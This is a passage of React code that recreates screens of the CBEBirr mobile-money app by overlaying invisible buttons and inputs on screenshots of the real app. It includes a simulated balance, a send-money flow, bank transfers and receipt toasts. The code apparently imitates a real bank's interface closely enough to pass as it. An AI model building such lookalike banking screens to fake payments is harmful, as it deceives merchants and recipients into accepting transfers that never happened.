                    left: '60.0%',
                    width: '20.0%',
                    height: sliceHeightPct(12.5, 1527, 191),
                  }}
                  aria-label="Mini Apps Active Tab"
                  className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                />

                {/* Tab 5: Others */}
                <button
                  type="button"
                  onClick={() => setCurrentStep(5)}
                  style={{
                    position: 'absolute',
                    bottom: '0%',
                    left: '80.0%',
                    width: '20.0%',
                    height: sliceHeightPct(11.0, 1527, 191),
                  }}
                  aria-label="Go to Others Page"
                  className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                />
              </PngSlice>

              {/* Action Toast Feedback */}
              {receiptToast && (
                <div
                  style={{
                    position: 'absolute',
                    bottom: '12%',
                    left: '10%',
                    width: '80%',
                    fontSize: 'calc(2.6 * var(--cbe-u))',
                  }}
                  className="z-50 text-center font-semibold text-white bg-black/85 py-2 px-3 rounded-full shadow-xl backdrop-blur-xs"
                >
                  {receiptToast}
                </div>
              )}
            </motion.div>
          )}

          {/* STEP 14: PAY SCREEN (Matching pay_screen__1bc1c4bb.png & pay_screen_page__a1135e48.png) */}
          {currentStep === 14 && (
            <motion.div
              key="step-14-pay"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              transition={{ duration: 0.06, ease: 'easeOut' }}
              className="absolute inset-0 w-full h-full bg-[#e0e0e0] flex flex-col overflow-hidden select-none"
            >
              {/* 1. FIXED TOP: PAY BILL HEADER (CLEAN PNG + CRISP BILINGUAL OVERLAYS) */}
              <div
                className="shrink-0 w-full z-20 shadow-md relative overflow-hidden bg-[#8c288e]"
                style={{ aspectRatio: '720 / 232' }}
              >
                {/* eslint-disable-next-line @next/next/no-img-element */}
                <img
                  src="/screens/clean/pay_fixed_top_notext.png"
                  alt="CBEBirr Pay Bill Header"
                  className="w-full h-auto block pointer-events-none"
                  draggable={false}
                />

                {/* Crisp Header Title: Pay Bill / ክፍያ ይፈጽሙ */}
                <div
                  style={{
                    position: 'absolute',
                    top: '21.5%',
                    left: '20.0%',
                    width: '60.0%',
                    height: '16.5%',
                  }}
                  className="pointer-events-none select-none flex items-center justify-center z-10"
                >
                  <span
                    style={{ fontSize: 'calc(2.8 * var(--cbe-u))', fontWeight: 700 }}
                    className="text-white leading-none whitespace-nowrap font-sans tracking-wide"
                  >
                    {CBE_UI_TEXT.pay.headerTitle[appLang]}
                  </span>
                </div>

                {/* Hotspot: Search Icon (disabled / no action) */}
                <button
                  type="button"
                  onClick={() => {}}
                  style={{
                    position: 'absolute',
                    top: '15.0%',
                    right: '13.5%',
                    width: '9.0%',
                    height: '28.0%',
                  }}
                  aria-label="Search"
                  className="bg-transparent border-0 outline-none z-20 rounded-full"
                />

                {/* Interactive Language Toggle (EN / አማ) */}
                <button
                  type="button"
                  onClick={toggleAppLang}
                  style={{
                    position: 'absolute',
                    top: '21.5%',
                    right: '1.8%',
                    width: '7.5%',
                    height: '23.0%',
                  }}
                  aria-label="Language Toggle"
                  title="Change Language / ቋንቋ ይምረጡ"
                  className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30 rounded-lg flex items-center justify-center"
                >
                  <span
                    style={{ fontSize: 'calc(2.3 * var(--cbe-u))', fontWeight: 600 }}
                    className="text-white leading-none whitespace-nowrap font-sans"
                  >
                    {CBE_UI_TEXT.langBadge[appLang]}
                  </span>
                </button>
              </div>

              {/* 2. SCROLLABLE MIDDLE: ALL 7 PAY CARDS (CLEAN PNG + CRISP BILINGUAL LABELS) */}
              <div
                ref={payScrollRef}
                onPointerDown={handlePayPointerDown}
                onPointerMove={handlePayPointerMove}
                onPointerUp={handlePayPointerUp}
                onPointerCancel={handlePayPointerUp}
                className="flex-1 w-full overflow-y-auto overflow-x-hidden scroll-smooth touch-pan-y cursor-grab active:cursor-grabbing select-none bg-[#e0e0e0]"
                style={{
                  scrollbarWidth: 'none',
                  msOverflowStyle: 'none',
                  WebkitOverflowScrolling: 'touch',
                }}
              >
                <div className="w-full flex flex-col items-center bg-[#e0e0e0]">
                  <div className="relative w-full">
                    {/* eslint-disable-next-line @next/next/no-img-element */}
                    <img
                      src="/screens/clean/pay_middle_scroll_notext.png"
                      alt="CBEBirr Pay Bill Services and Utilities"
                      className="w-full h-auto block object-contain pointer-events-none"
                      draggable={false}
                    />

                    {/* Crisp Bilingual Titles & Descriptions for all 7 Pay Bill Cards */}
                    {CBE_UI_TEXT.pay.cards.map((card) => (
                      <div
                        key={card.id}
                        style={{
                          position: 'absolute',
                          top: `${card.topPct}%`,
                          left: '21.9%',
                          width: '61.5%',
                          height: `${card.heightPct}%`,
                        }}
                        className="pointer-events-none select-none flex flex-col justify-center gap-[calc(0.65*var(--cbe-u))] z-10 overflow-hidden"
                      >
                        <span
                          style={{ fontSize: 'calc(2.55 * var(--cbe-u))', fontWeight: 700, color: '#1f1f1f' }}
                          className="leading-tight whitespace-nowrap font-sans"
                        >
                          {card.title[appLang]}
                        </span>
                        <span
                          style={{
                            fontSize: appLang === 'am' ? 'calc(1.92 * var(--cbe-u))' : 'calc(2.00 * var(--cbe-u))',
                            fontWeight: 400,
                            color: '#555555',
                          }}
                          className="leading-[1.28] font-sans"
                        >
                          {card.description[appLang]}
                        </span>
                      </div>
                    ))}
                  </div>

                  {/* Pay Bill options do nothing on click (scroll-only view) */}
                  <div className="w-full h-8 bg-[#e0e0e0]" />
                </div>
              </div>

              {/* 3. FIXED BOTTOM: PAY ACTIVE NAVIGATION BAR (CLEAN PNG + CRISP BILINGUAL LABELS) */}
              <div
                className="shrink-0 w-full z-20 select-none relative bg-[#e0e0e0]"
                style={{ aspectRatio: '720 / 167' }}
              >
                {/* eslint-disable-next-line @next/next/no-img-element */}
                <img
                  src="/screens/clean/pay_fixed_bottom_notext.png"
                  alt="CBEBirr Bottom Navigation - Pay Active"
                  className="w-full h-auto block drop-shadow-2xl pointer-events-none"
                  draggable={false}
                />

                {/* Crisp Bottom Nav Labels (Inactive Tabs; Pay is active raised icon) */}
                {[
                  { label: CBE_UI_TEXT.nav.home[appLang], left: '0%' },
                  { label: CBE_UI_TEXT.nav.cbebeje[appLang], left: '40%' },
                  { label: CBE_UI_TEXT.nav.miniApps[appLang], left: '60%' },
                  { label: CBE_UI_TEXT.nav.others[appLang], left: '80%' },
                ].map((tab) => (
                  <div
                    key={tab.left}
                    style={{ position: 'absolute', top: '70.5%', left: tab.left, width: '20%' }}
                    className="pointer-events-none select-none flex justify-center z-20"
                  >
                    <span
                      style={{ fontSize: appLang === 'am' ? 'calc(1.90 * var(--cbe-u))' : 'calc(2.05 * var(--cbe-u))', fontWeight: 400 }}
                      className="text-white leading-none whitespace-nowrap font-sans"
                    >
                      {tab.label}
                    </span>
                  </div>
                ))}

                {/* Hotspot: Click "Home" tab to navigate back to Home Page (Step 4) */}
                <button
                  type="button"
                  onClick={() => setCurrentStep(4)}
                  style={{
                    position: 'absolute',
                    top: '25.0%',
                    left: '0.0%',
                    width: '20.0%',
                    height: '75.0%',
                  }}
                  aria-label="Return to Home Page"
                  className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                />

                {/* Hotspot: Click "Pay" tab (already active) */}
                <button
                  type="button"
                  onClick={() => {}}
                  style={{
                    position: 'absolute',
                    top: '15.0%',
                    left: '20.0%',
                    width: '20.0%',
                    height: '85.0%',
                  }}
                  aria-label="Pay Active Tab"
                  className="bg-transparent border-0 outline-none z-30"
                />

                {/* Hotspot: Click "CBEBeje" center tab to navigate to CBEBeje (Step 12) */}
                <button
                  type="button"
                  onClick={() => setCurrentStep(12)}
                  style={{
                    position: 'absolute',
                    top: '25.0%',
                    left: '40.0%',
                    width: '20.0%',
                    height: '75.0%',
                  }}
                  aria-label="Go to CBEBeje"
                  className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                />

                {/* Hotspot: Click "Mini Apps" tab to navigate to Mini Apps (Step 13) */}
                <button
                  type="button"
                  onClick={() => setCurrentStep(13)}
                  style={{
                    position: 'absolute',
                    top: '25.0%',
                    left: '60.0%',
                    width: '20.0%',
                    height: '75.0%',
                  }}
                  aria-label="Go to Mini Apps"
                  className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                />

                {/* Hotspot: Click "Others" tab to navigate to Others Page (Step 5) */}
                <button
                  type="button"
                  onClick={() => setCurrentStep(5)}
                  style={{
                    position: 'absolute',
                    top: '25.0%',
                    left: '80.0%',
                    width: '20.0%',
                    height: '75.0%',
                  }}
                  aria-label="Go to Others Page"
                  className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                />
              </div>

              {/* Action Toast Feedback */}
              {receiptToast && (
                <div
                  style={{
                    position: 'absolute',
                    bottom: '12%',
                    left: '10%',
                    width: '80%',
                    fontSize: 'calc(2.6 * var(--cbe-u))',
                  }}
                  className="z-50 text-center font-semibold text-white bg-black/85 py-2 px-3 rounded-full shadow-xl backdrop-blur-xs"
                >
                  {receiptToast}
                </div>
              )}
            </motion.div>
          )}

          {/* STEP 15: CBEBIRR SEND MONEY BY PHONE NUMBER SCREEN (Screenshot_20261105-141425.png) */}
          {currentStep === 15 && (() => {
            const phoneTopSliceH = showPhoneReason ? 800 : 492;
            return (
            <motion.div
              key="step-15-send-money-phone"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              transition={{ duration: 0.06, ease: 'easeOut' }}
              className="absolute inset-0 w-full h-full bg-[#eeeeee] flex flex-col overflow-hidden select-none"
            >
              <div
                className={`w-full h-full overflow-y-auto overflow-x-hidden bg-[#eeeeee] ${isPhoneTransferring ? 'pointer-events-none select-none' : ''}`}
                style={{ scrollbarWidth: 'none', msOverflowStyle: 'none' }}
              >
                <div className="min-h-full w-full flex flex-col bg-[#eeeeee]">
                  <PngSlice
                    src="/screens/screen_send_money_phone.png"
                    alt="Send Money By Phone Number"
                    naturalWidth={720}
                    naturalHeight={1527}
                    sliceY={0}
                    sliceHeight={phoneTopSliceH}
                  >
                    {/* Hotspot: Top Header Back Button (Navigates to Home Step 4) */}
                    <button
                      type="button"
                      onClick={() => {
                        setPhoneTransferError('');
                        setPhoneReceiverNumber('');
                        setPhoneReceiverName('');
                        setPhoneSendAmount('');
                        setPhoneReason('');
                        setShowPhoneReason(false);
                        setTransferPin('');
                        hasTriggeredUssdForPhoneRef.current = false;
                        hasResolvedPhoneUssdNameRef.current = false;
                        setIsResolvingPhoneUssdReceiver(false);
                        setCurrentStep(4);
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(1.2, 1527, 0, phoneTopSliceH),
                        left: '2.5%',
                        width: '16.0%',
                        height: sliceHeightPct(5.2, 1527, phoneTopSliceH),
                      }}
                      aria-label="Back to Home"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-20 rounded-full"
                    />

                    {/* Hotspot: Top Header Search / Saved Contacts (Long-press ONLY) */}
                    <button
                      type="button"
                      onPointerDown={startSearchLongPress}
                      onPointerUp={endSearchLongPress}
                      onPointerCancel={cancelSearchLongPress}
                      onPointerLeave={cancelSearchLongPress}
                      onTouchStart={startSearchLongPress}
                      onTouchEnd={endSearchLongPress}
                      onMouseDown={startSearchLongPress}
                      onMouseUp={endSearchLongPress}
                      onClick={(e) => {
                        e.preventDefault();
                        e.stopPropagation();
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(1.5, 1527, 0, phoneTopSliceH),
                        left: '81.0%',
                        width: '10.0%',
                        height: sliceHeightPct(4.8, 1527, phoneTopSliceH),
                      }}
                      aria-label="Manage Receivers (Long-press)"
                      title="Long press to manage saved receivers"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-20 rounded-full touch-none"
                    />

                    {/* Hotspot: Top Header Language Switcher (EN / አማ -> Opens Change Language Screen) */}
                    <button
                      type="button"
                      onClick={openChangeLanguageScreen}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(1.2, 1527, 0, phoneTopSliceH),
                        left: '91.0%',
                        width: '8.0%',
                        height: sliceHeightPct(5.2, 1527, phoneTopSliceH),
                      }}
                      aria-label="Change Language"
                      title="Change Language / ቋንቋ ይምረጡ"
                      className={`cursor-pointer border-0 outline-none active:opacity-60 transition-opacity z-30 rounded-lg flex items-center justify-center ${
                        appLang === 'am' ? 'bg-[#8d288e]' : 'bg-transparent'
                      }`}
                    >
                      {appLang === 'am' && (
                        <span
                          style={{ fontSize: 'calc(2.3 * var(--cbe-u))', fontWeight: 600 }}
                          className="text-white leading-none font-sans"
                        >
                          {CBE_UI_TEXT.langBadge[appLang]}
                        </span>
                      )}
                    </button>

                    {/* Field 1: Receivers Phone Input Area (Strictly 10 digits, e.g. 0969096909) */}
                    <div
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(12.9, 1527, 0, phoneTopSliceH),
                        left: '21.4%',
                        width: '59.7%',
                        height: sliceHeightPct(5.4, 1527, phoneTopSliceH),
                      }}
                      className="z-20 flex items-center bg-transparent"
                    >
                      <input
                        type="tel"
                        inputMode="numeric"
                        maxLength={10}
                        disabled={isPhoneTransferring}
                        value={phoneReceiverNumber}
                        onChange={(e) => {
                          const raw = e.target.value.replace(/\D/g, '').slice(0, 10);
                          setPhoneReceiverNumber(raw);
                          if (phoneTransferError) setPhoneTransferError('');
                          if (raw.length === 10) {
                            const matched = savedPhoneReceivers.find((r) => {
                              const d = r.accountNumber.replace(/\D/g, '');
                              return d === raw || (d.length >= 9 && d.slice(-9) === raw.slice(-9));
                            });
                            const cleanMatchedPhoneName = matched
                              ? sanitizeResolvedReceiverName(matched.accountName)
                              : '';
                            if (cleanMatchedPhoneName) {
                              setPhoneReceiverName(cleanMatchedPhoneName);
                              hasTriggeredUssdForPhoneRef.current = true;
                              hasResolvedPhoneUssdNameRef.current = true;
                            } else {
                              setPhoneReceiverName('');
                              hasTriggeredUssdForPhoneRef.current = false;
                              hasResolvedPhoneUssdNameRef.current = false;
                            }
                          } else {
                            setPhoneReceiverName('');
                            hasTriggeredUssdForPhoneRef.current = false;
                            hasResolvedPhoneUssdNameRef.current = false;
                          }
                        }}
                        placeholder="Receivers Phone"
                        style={{ fontSize: 'calc(2.68 * var(--cbe-u))', fontWeight: 400 }}
                        className="w-full h-full bg-transparent text-[#262626] outline-none px-1 placeholder:text-[#7c7784]"
                      />
                    </div>

                    {/* Hotspot: QR Code Icon on right of Receivers Phone */}
                    <button
                      type="button"
                      onClick={(e) => {
                        e.preventDefault();
                        e.stopPropagation();
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(12.8, 1527, 0, phoneTopSliceH),
                        left: '81.5%',
                        width: '9.5%',
                        height: sliceHeightPct(5.5, 1527, phoneTopSliceH),
                      }}
                      aria-label="QR Code Icon"
                      className="cursor-default bg-transparent border-0 outline-none z-20 rounded-xl"
                    />

                    {/* Receiver Name */}
                    {phoneReceiverNumber.length === 10 && phoneReceiverName ? (
                      <div
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(19.2, 1527, 0, phoneTopSliceH),
                          left: '5.0%',
                          width: '90.0%',
                          height: sliceHeightPct(2.4, 1527, phoneTopSliceH),
                          fontSize: 'calc(2.85 * var(--cbe-u))',
                          fontWeight: 500,
                        }}
                        className="flex items-center justify-center text-center text-[#18181b] tracking-tight z-20 pointer-events-none select-none animate-in fade-in duration-150"
                      >
                        <span>{phoneReceiverName}</span>
                      </div>
                    ) : null}

                    {/* Field 2: Amount Input Area */}
                    <div
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(25.1, 1527, 0, phoneTopSliceH),
                        left: '21.0%',
                        width: '60.5%',
                        height: sliceHeightPct(5.4, 1527, phoneTopSliceH),
                      }}
                      className="z-20 flex items-center bg-transparent"
                    >
                      <input
                        ref={phoneAmountInputRef}
                        type="text"
                        inputMode="decimal"
                        disabled={isPhoneTransferring}
                        value={phoneSendAmount}
                        onChange={(e) => {
                          const raw = e.target.value.replace(/[^0-9.]/g, '');
                          setPhoneSendAmount(raw);
                          if (phoneTransferError) setPhoneTransferError('');
                        }}
                        onFocus={handlePhoneAmountFieldInteraction}
                        onClick={handlePhoneAmountFieldInteraction}
                        onTouchEnd={handlePhoneAmountFieldInteraction}
                        placeholder="Amount"
                        style={{ fontSize: 'calc(2.68 * var(--cbe-u))', fontWeight: 400 }}
                        className={`w-full h-full bg-transparent text-[#262626] outline-none px-1 placeholder:text-[#7c7784] ${isPhoneTransferring ? 'pointer-events-none opacity-60' : ''}`}
                      />
                    </div>

                    {/* Hotspot: Calculator quick amount button */}
                    <button
                      type="button"
                      disabled={isPhoneTransferring}
                      onClick={() => openCalculator('phone_number', phoneSendAmount)}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(25.0, 1527, 0, phoneTopSliceH),
                        left: '81.5%',
                        width: '9.5%',
                        height: sliceHeightPct(5.5, 1527, phoneTopSliceH),
                      }}
                      aria-label="Calculator"
                      title="Calculator"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-20 rounded-xl"
                    />

                    {/* Expanded Reason Field + Clickable Reason Label to Hide Back */}
                    {showPhoneReason && (
                      <>
                        <button
                          type="button"
                          onClick={() => setShowPhoneReason(false)}
                          style={{
                            position: 'absolute',
                            top: sliceTopPct(31.8, 1527, 0, phoneTopSliceH),
                            left: '7.5%',
                            width: '22.0%',
                            height: sliceHeightPct(2.6, 1527, phoneTopSliceH),
                          }}
                          aria-label="Hide Reason"
                          className="cursor-pointer bg-transparent border-0 outline-none z-30"
                        />

                        <div
                          style={{
                            position: 'absolute',
                            top: sliceTopPct(35.2, 1527, 0, phoneTopSliceH),
                            left: '21.0%',
                            width: '69.5%',
                            height: sliceHeightPct(5.4, 1527, phoneTopSliceH),
                          }}
                          className="z-20 flex items-center bg-transparent"
                        >
                          <input
                            type="text"
                            disabled={isPhoneTransferring}
                            value={phoneReason}
                            onChange={(e) => setPhoneReason(e.target.value)}
                            placeholder="Reason"
                            style={{ fontSize: 'calc(2.68 * var(--cbe-u))', fontWeight: 400 }}
                            className="w-full h-full bg-transparent text-[#262626] outline-none px-1 placeholder:text-[#7c7784]"
                          />
                        </div>

                        {phoneTransferError && (
                          <div
                            style={{
                              position: 'absolute',
                              top: sliceTopPct(41.2, 1527, 0, phoneTopSliceH),
                              left: '9.0%',
                              width: '82.0%',
                              fontSize: 'calc(2.6 * var(--cbe-u))',
                            }}
                            className="text-[#d32f2f] font-medium text-center z-20"
                          >
                            {phoneTransferError}
                          </div>
                        )}

                        <button
                          type="button"
                          disabled={isPhoneTransferring}
                          onClick={() => {
                            const clean = phoneReceiverNumber.replace(/\D/g, '');
                            if (clean.length < 9) {
                              setPhoneTransferError('እባክዎ ትክክለኛ የስልክ ቁጥር ያስገቡ (09... ወይም 07...)');
                              return;
                            }
                            const amt = parseFloat(phoneSendAmount);
                            if (isNaN(amt) || amt <= 0) {
                              setPhoneTransferError('እባክዎ የሚተላለፍ የገንዘብ መጠን ያስገቡ');
                              return;
                            }
                            if (amt > balance) {
                              setPhoneTransferError('በቂ ያልሆነ ሂሳብ (Insufficient balance)');
                              return;
                            }
                            setPhoneTransferError('');
                            setTransferSource('phone_number');
                            setTransferPin('');
                            setCurrentStep(7);
                          }}
                          style={{
                            position: 'absolute',
                            top: sliceTopPct(43.5, 1527, 0, phoneTopSliceH),
                            left: '9.2%',
                            width: '81.5%',
                            height: sliceHeightPct(5.2, 1527, phoneTopSliceH),
                          }}
                          aria-label="Send Money"
                          className="cursor-pointer bg-transparent border-0 outline-none active:opacity-70 transition-opacity z-20 rounded-2xl"
                        />

                        {isPhoneTransferring && (
                          <div
                            style={{
                              position: 'absolute',
                              top: sliceTopPct(43.0, 1527, 0, phoneTopSliceH),
                              left: '50%',
                              transform: 'translateX(-50%)',
                              width: 'calc(27.7778 * var(--cbe-u))',
                            }}
                            className="z-40 pointer-events-none"
                          >
                            <CBETransferLoadingBox className="w-full" />
                          </div>
                        )}
                      </>
                    )}
                  </PngSlice>

                  {/* Collapsed Reason Strip ("⊕ Add Reason +") + Original Send Money Button Slice */}
                  {!showPhoneReason && (
                    <>
                      <div className="w-full bg-[#eeeeee] flex justify-center">
                        <div
                          style={{ width: '92.639%', marginLeft: '-0.14%' }}
                          className="bg-[#f7f2fa] px-[calc(1.4*var(--cbe-u))] pt-[calc(1.2*var(--cbe-u))] pb-[calc(2.0*var(--cbe-u))]"
                        >
                          <button
                            type="button"
                            onClick={() => setShowPhoneReason(true)}
                            className="inline-flex items-center gap-[calc(1.8*var(--cbe-u))] text-[#8c288e] hover:opacity-80 active:scale-[0.98] transition-all cursor-pointer bg-transparent border-0 outline-none py-[calc(0.6*var(--cbe-u))]"
                          >
                            <svg
                              viewBox="0 0 24 24"
                              style={{ width: 'calc(4.6 * var(--cbe-u))', height: 'calc(4.6 * var(--cbe-u))' }}
                              fill="none"
                              stroke="#8c288e"
                              strokeWidth="2"
                              strokeLinecap="round"
                              strokeLinejoin="round"
                              aria-hidden="true"
                            >
                              <circle cx="12" cy="12" r="9.5" />
                              <path d="M12 8v8" />
                              <path d="M8 12h8" />
                            </svg>
                            <span style={{ fontSize: 'calc(2.95 * var(--cbe-u))', fontWeight: 400 }}>
                              Add Reason +
                            </span>
                          </button>

                          {phoneTransferError && (
                            <div
                              style={{ fontSize: 'calc(2.6 * var(--cbe-u))' }}
                              className="mt-[calc(1.4*var(--cbe-u))] text-center text-[#d32f2f] font-medium"
                            >
                              {phoneTransferError}
                            </div>
                          )}
                        </div>
                      </div>

                      <PngSlice
                        src="/screens/screen_send_money_phone.png"
                        alt="Send Money Button"
                        naturalWidth={720}
                        naturalHeight={1527}
                        sliceY={650}
                        sliceHeight={150}
                      >
                        <button
                          type="button"
                          disabled={isPhoneTransferring}
                          onClick={() => {
                            const clean = phoneReceiverNumber.replace(/\D/g, '');
                            if (clean.length < 9) {
                              setPhoneTransferError('እባክዎ ትክክለኛ የስልክ ቁጥር ያስገቡ (09... ወይም 07...)');
                              return;
                            }
                            const amt = parseFloat(phoneSendAmount);
                            if (isNaN(amt) || amt <= 0) {
                              setPhoneTransferError('እባክዎ የሚተላለፍ የገንዘብ መጠን ያስገቡ');
                              return;
                            }
                            if (amt > balance) {
                              setPhoneTransferError('በቂ ያልሆነ ሂሳብ (Insufficient balance)');
                              return;
                            }
                            setPhoneTransferError('');
                            setTransferSource('phone_number');
                            setTransferPin('');
                            setCurrentStep(7);
                          }}
                          style={{
                            position: 'absolute',
                            top: sliceTopPct(43.5, 1527, 650, 150),
                            left: '9.2%',
                            width: '81.5%',
                            height: sliceHeightPct(5.2, 1527, 150),
                          }}
                          aria-label="Send Money"
                          className="cursor-pointer bg-transparent border-0 outline-none active:opacity-70 transition-opacity z-20 rounded-2xl"
                        />

                        {isPhoneTransferring && (
                          <div
                            style={{
                              position: 'absolute',
                              top: sliceTopPct(43.0, 1527, 650, 150),
                              left: '50%',
                              transform: 'translateX(-50%)',
                              width: 'calc(27.7778 * var(--cbe-u))',
                            }}
                            className="z-40 pointer-events-none"
                          >
                            <CBETransferLoadingBox className="w-full" />
                          </div>
                        )}
                      </PngSlice>
                    </>
                  )}

                  {/* Recent Previous Phone Transfers ONLY (Max 2, 24h auto-reset -> Empty recent records) */}
                  <RecentTransferAccountsList
                    items={phoneRecentRecipients}
                    maxItems={2}
                    showEmptyState={true}
                    topPaddingClass="pt-[calc(12*var(--cbe-u))]"
                    onSelect={(item) => {
                      setPhoneTransferError('');
                      setPhoneReceiverNumber(item.accountNumber);
                      setPhoneReceiverName(item.name);
                      hasTriggeredUssdForPhoneRef.current = true;
                      hasResolvedPhoneUssdNameRef.current = true;
                    }}
                    onDelete={(item) => dismissRecentAccount('phone', item.accountNumber)}
                  />

                  {phoneRecentRecipients.length > 0 && (
                    <div className="flex-1 min-h-0 w-full bg-[#eeeeee]" />
                  )}
                </div>
              </div>

              {/* Toast Message */}
              {receiptToast && (
                <div
                  style={{
                    position: 'absolute',
                    bottom: '12%',
                    left: '10%',
                    width: '80%',
                    fontSize: 'calc(2.6 * var(--cbe-u))',
                  }}
                  className="z-50 text-center font-semibold text-white bg-black/85 py-2 px-3 rounded-full shadow-xl backdrop-blur-xs"
                >
                  {receiptToast}
                </div>
              )}
            </motion.div>
            );
          })()}

          {/* STEP 16: CBEBIRR TRANSFER TO OTHER BANKS SCREEN (screen_bank_transfer_base.png) */}
          {currentStep === 16 && (() => {
            const bankTopSliceH = showBankReason ? 905 : 632;
            return (
            <motion.div
              key="step-16-bank-transfer"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              transition={{ duration: 0.06, ease: 'easeOut' }}
              className="absolute inset-0 w-full h-full bg-[#eeeeee] flex flex-col overflow-hidden select-none"
            >
              <div
                className={`w-full h-full overflow-y-auto overflow-x-hidden bg-[#eeeeee] ${isBankTransferring ? 'pointer-events-none select-none' : ''}`}
                style={{ scrollbarWidth: 'none', msOverflowStyle: 'none' }}
              >
                <div className="min-h-full w-full flex flex-col bg-[#eeeeee]">
                  <PngSlice
                    src="/assets/banks/screen_bank_transfer_base.png"
                    alt="CBEBirr Transfer To Other Banks"
                    naturalWidth={720}
                    naturalHeight={1527}
                    sliceY={0}
                    sliceHeight={bankTopSliceH}
                  >
                    {/* Hotspot 1: Top Bar Purple Back Button -> Returns to Home Page (Step 4) */}
                      <button
                        type="button"
                        onClick={() => {
                          setBankTransferError('');
                          setSelectedBank(null);
                          setBankAccountNumber('');
                          setBankReceiverName('');
                          setBankAmount('');
                          setBankReason('');
                          setShowBankReason(false);
                          setTransferPin('');
                          hasTriggeredUssdForBankRef.current = false;
                          hasResolvedBankUssdNameRef.current = false;
                          setCurrentStep(4);
                        }}
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(0.8, 1527, 0, bankTopSliceH),
                          left: '2.5%',
                          width: '15.0%',
                          height: sliceHeightPct(4.8, 1527, bankTopSliceH),
                        }}
                        aria-label="Back to Home"
                        className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-20 rounded-xl"
                      />

                    {/* Hotspot: Top Header Search Icon (Long-press ONLY to open Saved Bank Receivers) */}
                    <button
                      type="button"
                      onPointerDown={startSearchLongPress}
                      onPointerUp={endSearchLongPress}
                      onPointerCancel={cancelSearchLongPress}
                      onPointerLeave={cancelSearchLongPress}
                      onTouchStart={startSearchLongPress}
                      onTouchEnd={endSearchLongPress}
                      onMouseDown={startSearchLongPress}
                      onMouseUp={endSearchLongPress}
                      onClick={(e) => {
                        e.preventDefault();
                        e.stopPropagation();
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(0.8, 1527, 0, bankTopSliceH),
                        left: '81.5%',
                        width: '10.0%',
                        height: sliceHeightPct(5.2, 1527, bankTopSliceH),
                      }}
                      aria-label="Manage Saved Bank Receivers (Long-press)"
                      title="Long press to manage saved bank accounts"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-20 rounded-full touch-none"
                    />

                    {/* Hotspot: Top Header Language Switcher (EN / አማ -> Opens Change Language Screen) */}
                    <button
                      type="button"
                      onClick={openChangeLanguageScreen}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(0.8, 1527, 0, bankTopSliceH),
                        left: '91.5%',
                        width: '7.5%',
                        height: sliceHeightPct(5.2, 1527, bankTopSliceH),
                      }}
                      aria-label="Change Language"
                      title="Change Language / ቋንቋ ይምረጡ"
                      className={`cursor-pointer border-0 outline-none active:opacity-60 transition-opacity z-30 rounded-lg flex items-center justify-center ${
                        appLang === 'am' ? 'bg-[#8d288e]' : 'bg-transparent'
                      }`}
                    >
                      {appLang === 'am' && (
                        <span
                          style={{ fontSize: 'calc(2.3 * var(--cbe-u))', fontWeight: 600 }}
                          className="text-white leading-none font-sans"
                        >
                          {CBE_UI_TEXT.langBadge[appLang]}
                        </span>
                      )}
                    </button>

                    {/* Hotspot 2: * Banks Selector Box -> Opens Select Banks Bottom Sheet */}
                    <button
                      type="button"
                      onClick={() => {
                        setBankTransferError('');
                        setIsSelectBankSheetOpen(true);
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(11.8, 1527, 0, bankTopSliceH),
                        left: '8.5%',
                        width: '83.0%',
                        height: sliceHeightPct(8.8, 1527, bankTopSliceH),
                      }}
                      aria-label="Select Bank"
                      className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/5 transition-colors z-20 rounded-2xl flex items-center"
                    >
                      <div
                        style={{
                          marginLeft: '19.0%',
                          width: '66%',
                        }}
                        className="flex items-center text-left pointer-events-none select-none"
                      >
                        <span
                          style={{ fontSize: 'calc(2.72 * var(--cbe-u))' }}
                          className={`truncate ${
                            selectedBank
                              ? 'font-medium text-[#1c1b1f]'
                              : 'font-normal text-[#8c8291]'
                          }`}
                        >
                          {selectedBank ? selectedBank.name : 'Banks'}
                        </span>
                      </div>
                    </button>

                    {/* Contact icon on Bank Account field */}
                    <button
                      type="button"
                      onClick={(e) => {
                        e.preventDefault();
                        e.stopPropagation();
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(22.8, 1527, 0, bankTopSliceH),
                        left: '8.5%',
                        width: '12.5%',
                        height: sliceHeightPct(6.2, 1527, bankTopSliceH),
                      }}
                      aria-label="Bank Account Contact Icon"
                      className="cursor-default bg-transparent border-0 outline-none z-20"
                    />

                    {/* Functional Input: Bank Account Number */}
                    <div
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(23.0, 1527, 0, bankTopSliceH),
                        left: '21.5%',
                        width: '69.0%',
                        height: sliceHeightPct(5.8, 1527, bankTopSliceH),
                      }}
